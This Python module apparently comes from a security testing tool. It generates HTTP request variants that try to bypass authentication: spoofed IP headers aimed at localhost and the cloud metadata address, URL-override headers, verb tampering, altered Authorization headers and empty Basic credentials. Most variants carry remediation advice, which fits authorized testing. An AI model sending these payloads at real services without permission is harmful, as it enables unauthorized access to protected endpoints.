"""Request-layer bypass attempts — not token manipulations.

These live outside the JWT world entirely:
  - IP spoofing via X-Forwarded-For / X-Real-IP etc. to trick ACLs
  - X-Original-URL / X-Rewrite-URL path override
  - HTTP verb tampering (POST vs GET) and X-HTTP-Method-Override
  - Authorization header case sensitivity (Authorization vs authorization)
  - Basic auth with empty password
  - Multiple cookies precedence
"""
from __future__ import annotations

from commonkit.wordlists import IP_SPOOF_HEADERS, SPOOF_IPS, ALL_VERBS
from wraith.mutations import TokenVariant


def build_ip_spoof(base_path: str = "/admin") -> list[TokenVariant]:
    variants = []
    for header in IP_SPOOF_HEADERS:
        for ip in ("127.0.0.1", "localhost", "169.254.169.254"):
            variants.append(TokenVariant(
                module="headers", name=f"ip_spoof_{header}_{ip}",
                description=(
                    f"Set {header}: {ip} to convince the server the request "
                    f"originates from a trusted internal IP. Common bypass "
                    f"for /admin ACLs pinned to localhost."
                ),
                headers={header: ip},
                severity_hint="HIGH",
                remediation=(
                    f"Do not trust {header} for security decisions unless "
                    f"the upstream reverse proxy strips and rewrites it."
                ),
            ))
    return variants


def build_url_override(paths: list[str]) -> list[TokenVariant]:
    variants = []
    for p in paths:
        for header in ("X-Original-URL", "X-Rewrite-URL", "X-Override-URL"):
            variants.append(TokenVariant(
                module="headers", name=f"{header.lower()}_{p.replace('/', '_')}",
                description=(
                    f"Send request to '/' (allowed) but declare {header}: {p}. "
                    f"Some reverse proxies (IIS, older nginx configs) route "
                    f"based on the header, bypassing path-based ACLs."
                ),
                headers={header: p},
                path_override="/",
                severity_hint="HIGH",
                remediation=(
                    "Strip X-Original-URL / X-Rewrite-URL at the edge if "
                    "not deliberately used."
                ),
            ))
    return variants


def build_verb_tamper(paths: list[str]) -> list[TokenVariant]:
    variants = []
    # GET a POST endpoint (auth check on POST only) - and vice versa
    for verb in ("GET", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS", "TRACE"):
        variants.append(TokenVariant(
            module="headers", name=f"verb_{verb}",
            description=(
                f"Repeat the request as {verb}. If the auth middleware only "
                f"guards the original verb, {verb} bypasses it."
            ),
            method_override=verb,
            severity_hint="HIGH",
            remediation="Enforce auth in a middleware layer covering all verbs.",
        ))
    # X-HTTP-Method-Override header
    for verb in ("PUT", "DELETE", "PATCH"):
        variants.append(TokenVariant(
            module="headers", name=f"method_override_{verb}",
            description=(
                f"Send POST with X-HTTP-Method-Override: {verb}. Frameworks "
                f"that honor this header may route around auth checks."
            ),
            headers={"X-HTTP-Method-Override": verb},
            method_override="POST",
            severity_hint="MEDIUM",
        ))
    return variants


def build_auth_header_bypass(base_token: str) -> list[TokenVariant]:
    variants = []
    # Case variants
    for cased in ("authorization", "AUTHORIZATION", "AuThOrIzAtIoN"):
        variants.append(TokenVariant(
            module="headers", name=f"auth_case_{cased}",
            description=(
                f"Send auth header as '{cased}' instead of 'Authorization'. "
                f"Case-sensitive middleware misses this."
            ),
            headers={cased: f"Bearer {base_token}"},
            severity_hint="MEDIUM",
        ))
    # Empty basic auth
    variants.append(TokenVariant(
        module="headers", name="basic_auth_empty",
        description="Send 'Authorization: Basic Og==' (empty user:pass). Some middleware treats this as authenticated.",
        headers={"Authorization": "Basic Og=="},
        severity_hint="MEDIUM",
    ))
    # Bearer with token in query string instead
    variants.append(TokenVariant(
        module="headers", name="bearer_in_query",
        description="Move token to ?access_token=... query param. Some OAuth deployments accept both surfaces; header-only auth checks miss the query form.",
        headers={},
        severity_hint="LOW",
        remediation="Restrict token acceptance to a single surface (typically the Authorization header).",
    ))
    # Duplicate Authorization headers
    variants.append(TokenVariant(
        module="headers", name="duplicate_authorization",
        description="Send two Authorization headers; middleware behavior around duplicate headers is undefined and sometimes trusts the first.",
        headers={"Authorization": f"Bearer {base_token}, Bearer garbage"},
        severity_hint="LOW",
    ))
    return variants
